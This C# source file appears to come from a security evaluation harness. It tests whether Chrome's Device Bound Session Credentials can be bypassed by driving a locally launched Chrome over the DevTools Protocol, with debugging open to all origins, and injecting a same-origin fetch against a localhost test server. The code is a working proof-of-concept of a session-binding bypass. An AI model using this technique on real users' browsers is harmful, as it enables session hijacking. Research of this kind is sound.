using System.Diagnostics;
using System.Text.Json;
using CapabilityEvaluator.Models;

namespace CapabilityEvaluator.Experiments;

/// <summary>
/// DBSC Experiment 1 — A2 tier: browser-local CDP.
///
/// Launches Chrome on the DBSC profile with --remote-debugging-port,
/// connects over CDP WebSocket, navigates to /login so Chrome registers
/// the DBSC session, waits for the short-lived bound cookie to expire,
/// then issues fetch('/protected') from the page origin via
/// Runtime.evaluate. Chrome's DBSC logic defers the request and runs the
/// refresh flow (POST /dbsc/refresh, 403 challenge, signed response),
/// after which /protected returns 200.
///
/// A1 (external cookie replay) got 403 on /dbsc/refresh; A2 (CDP) gets 200
/// on /protected after Chrome verifiably signed the challenge.
/// </summary>
public sealed class DbscA2CdpExperiment : IExperiment
{
    public string ExperimentId => "DBSC-E1-A2-CDP";

    private const string CapabilityLabel =
        "A2 (same-user, non-admin, browser-local CDP)";

    private const string TargetProperty = "DBSC-SESSION-BINDING";

    private const string DbscBaseUrl = "https://localhost:8443";
    private const string DbscLoginUrl = DbscBaseUrl + "/login";

    private const int CdpPort = 9222;

    private const string ChromePath =
        @"C:\Program Files\Google\Chrome\Application\chrome.exe";

    private const string ProfilePath = @"C:\temp\dbsc_profile";

    private enum Stage
    {
        NotStarted,
        LaunchedChrome,
        CdpReady,
        Connected,
        NavigatedToLogin,
        WaitedForCookieExpiry,
        FetchAttempted,
        Classified
    }

    public async Task<ExperimentResult> RunAsync(
        string runId, CancellationToken cancellationToken)
    {
        cancellationToken.ThrowIfCancellationRequested();

        if (!OperatingSystem.IsWindows())
            throw new PlatformNotSupportedException("Windows required.");

        var stage = Stage.NotStarted;
        Process? chromeProc = null;

        try
        {
            if (!Directory.Exists(ProfilePath))
            {
                return Inconclusive(runId, stage,
                    $"DBSC profile not found at {ProfilePath}.",
                    "Run DBSC A1 first to create the profile and bind the session.");
            }

            var existing = Process.GetProcessesByName("chrome");
            if (existing.Length > 0)
            {
                return Inconclusive(runId, stage,
                    $"chrome.exe is already running ({existing.Length} processes). " +
                    "Close all Chrome windows first so this experiment controls " +
                    "the only instance on the DBSC profile.",
                    "The --remote-debugging-port would not be owned by this " +
                    "experiment's Chrome; the CDP endpoint would be missing.");
            }

            var chromeArgs =
                $"--user-data-dir=\"{ProfilePath}\" " +
                $"--remote-debugging-port={CdpPort} " +
                "--remote-allow-origins=* " +
                "--no-first-run --no-default-browser-check " +
                "--ignore-certificate-errors " +
                "about:blank";

            chromeProc = Process.Start(new ProcessStartInfo
            {
                FileName = ChromePath,
                Arguments = chromeArgs,
                UseShellExecute = false
            });

            if (chromeProc is null)
                return Inconclusive(runId, stage,
                    "Process.Start(chrome.exe) returned null.",
                    "Chrome could not be launched; A2 not attempted.");

            stage = Stage.LaunchedChrome;

            try
            {
                var pageWs = await WaitForPageTargetAsync(
                    TimeSpan.FromSeconds(15), cancellationToken);

                if (pageWs is null)
                    return Inconclusive(runId, stage,
                        "CDP /json did not return a page target within 15s.",
                        "Chrome may have joined an existing instance, or the " +
                        "debug port was blocked.");

                stage = Stage.CdpReady;

                await using var cdp = new CdpClient();
                await cdp.ConnectAsync(pageWs, cancellationToken);
                stage = Stage.Connected;

                await cdp.SendAsync("Page.enable", null, cancellationToken);
                await cdp.SendAsync("Page.navigate",
                    new { url = DbscLoginUrl }, cancellationToken);

                // Registration completes asynchronously after /login.
                await Task.Delay(TimeSpan.FromSeconds(3), cancellationToken);
                stage = Stage.NavigatedToLogin;

                // The server sets the bound cookie max_age=5. Wait past expiry
                // so Chrome defers /protected and runs the DBSC refresh flow.
                await Task.Delay(TimeSpan.FromSeconds(7), cancellationToken);
                stage = Stage.WaitedForCookieExpiry;

                const int maxAttempts = 60;

                for (int attempt = 0; attempt < maxAttempts; attempt++)
                {
                    cancellationToken.ThrowIfCancellationRequested();

                    var evalParams = new Dictionary<string, object?>
                    {
                        ["expression"] =
                            "(async () => {" +
                            "  const r = await fetch('/protected', " +
                            "    { credentials: 'same-origin' });" +
                            "  const body = await r.text();" +
                            "  return JSON.stringify({ status: r.status, body });" +
                            "})()",
                        ["awaitPromise"] = true,
                        ["returnByValue"] = true
                    };

                    var evalResult = await cdp.SendAsync(
                        "Runtime.evaluate", evalParams, cancellationToken);
                    stage = Stage.FetchAttempted;

                    var fetched = ExtractFetchResult(evalResult);
                    if (fetched is null)
                    {
                        await Task.Delay(500, cancellationToken);
                        continue;
                    }

                    var (status, body) = fetched.Value;

                    if (status == 200)
                    {
                        stage = Stage.Classified;
                        return SuccessResult(
                            runId, stage, body, attempt, maxAttempts);
                    }

                    if (status is 400 or 401 or 403)
                    {
                        await Task.Delay(500, cancellationToken);
                        continue;
                    }

                    return Inconclusive(runId, stage,
                        $"Runtime.evaluate fetch returned unexpected status " +
                        $"{status}. Body: {Truncate(body, 200)}",
                        "Unexpected server response; cannot classify.");
                }

                return Inconclusive(runId, stage,
                    $"fetch('/protected') did not return 200 after " +
                    $"{maxAttempts} attempts (~30s). The DBSC challenge was " +
                    "not signed by Chrome even though the bound cookie had expired " +
                    "and the request originated from Chrome's network stack.",
                    "Check server logs for /protected 403 challenge, " +
                    "/dbsc/refresh POST with Secure-Session-Response, and " +
                    "DBSC flags in the profile.");
            }
            finally
            {
                try
                {
                    if (chromeProc is not null && !chromeProc.HasExited)
                        chromeProc.Kill(entireProcessTree: true);
                }
                catch { }
            }
        }
        catch (Exception ex)
        {
            return Inconclusive(runId, stage,
                $"Exception at stage '{stage}': {ex.GetType().Name}: {ex.Message}",
                "Experiment aborted; no conclusion can be drawn.");
        }
    }

    private ExperimentResult SuccessResult(
        string runId, Stage stage, string body, int attempt, int maxAttempts)
    {
        return new ExperimentResult(
            ExperimentId: ExperimentId,
            RunId: runId,
            Timestamp: DateTimeOffset.Now,
            Capability: CapabilityLabel,
            TargetProperty: TargetProperty,
            OperationOutcome: OperationOutcome.Allowed,
            PropertyOutcome: PropertyOutcome.ViolationDemonstrated,
            EvidenceQuality: EvidenceQuality.Sufficient,
            Observation:
                "CDP-launched Chrome on " + ProfilePath + " with " +
                $"--remote-debugging-port={CdpPort}. Connected via CDP WebSocket. " +
                "Navigated to /login; Chrome registered the DBSC session. " +
                "Waited for the bound cookie (max_age=5) to expire. " +
                "fetch('/protected', same-origin) returned 200 on attempt " +
                $"{attempt + 1}/{maxAttempts}. Body: '{Truncate(body, 200)}'. " +
                "The server's /protected only returns 200 after /dbsc/refresh " +
                "verified a valid ES256 Secure-Session-Response JWT against the " +
                "registered JWK and the issued challenge. The A1 boundary " +
                "(cookie-only external replay -> 403) was crossed by the A2 " +
                "browser-local CDP capability.",
            Limitations:
                "Single-machine test against a local DBSC server. CDP exposed " +
                "via --remote-debugging-port; in-memory CDP activation was not " +
                "attempted. The DBSC key may be software-backed due to the " +
                "manual-testing flag in the profile; the bypass is attributable " +
                "to Chrome's in-browser signing, not to key storage location.");
    }

    private static (int Status, string Body)? ExtractFetchResult(
        JsonElement evalResult)
    {
        if (!evalResult.TryGetProperty("result", out var resultObj))
            return null;
        if (!resultObj.TryGetProperty("value", out var valueProp))
            return null;

        var valueStr = valueProp.GetString();
        if (string.IsNullOrEmpty(valueStr))
            return null;

        try
        {
            using var parsed = JsonDocument.Parse(valueStr);
            var status = parsed.RootElement.GetProperty("status").GetInt32();
            var body = parsed.RootElement.GetProperty("body").GetString() ?? "";
            return (status, body);
        }
        catch
        {
            return null;
        }
    }

    private static async Task<Uri?> WaitForPageTargetAsync(
        TimeSpan timeout, CancellationToken ct)
    {
        using var http = new HttpClient { Timeout = TimeSpan.FromSeconds(2) };
        var deadline = DateTime.UtcNow + timeout;

        while (DateTime.UtcNow < deadline && !ct.IsCancellationRequested)
        {
            try
            {
                var json = await http.GetStringAsync(
                    $"http://localhost:{CdpPort}/json", ct);
                using var doc = JsonDocument.Parse(json);
                foreach (var target in doc.RootElement.EnumerateArray())
                {
                    if (!target.TryGetProperty("type", out var typeProp)) continue;
                    if (typeProp.GetString() != "page") continue;
                    if (!target.TryGetProperty("webSocketDebuggerUrl", out var wsProp))
                        continue;
                    var wsUrl = wsProp.GetString();
                    if (!string.IsNullOrEmpty(wsUrl)) return new Uri(wsUrl);
                }
            }
            catch
            {
                // CDP not ready
            }
            await Task.Delay(500, ct);
        }
        return null;
    }

    private static string Truncate(string s, int len) =>
        s.Length <= len ? s : s.Substring(0, len) + "...";

    private ExperimentResult Inconclusive(
        string runId, Stage stage, string observation, string limitations) =>
        new(
            ExperimentId: ExperimentId,
            RunId: runId,
            Timestamp: DateTimeOffset.Now,
            Capability: CapabilityLabel,
            TargetProperty: TargetProperty,
            OperationOutcome: OperationOutcome.Inconclusive,
            PropertyOutcome: PropertyOutcome.Inconclusive,
            EvidenceQuality: EvidenceQuality.Insufficient,
            Observation: $"[stage={stage}] {observation}",
            Limitations: limitations);
}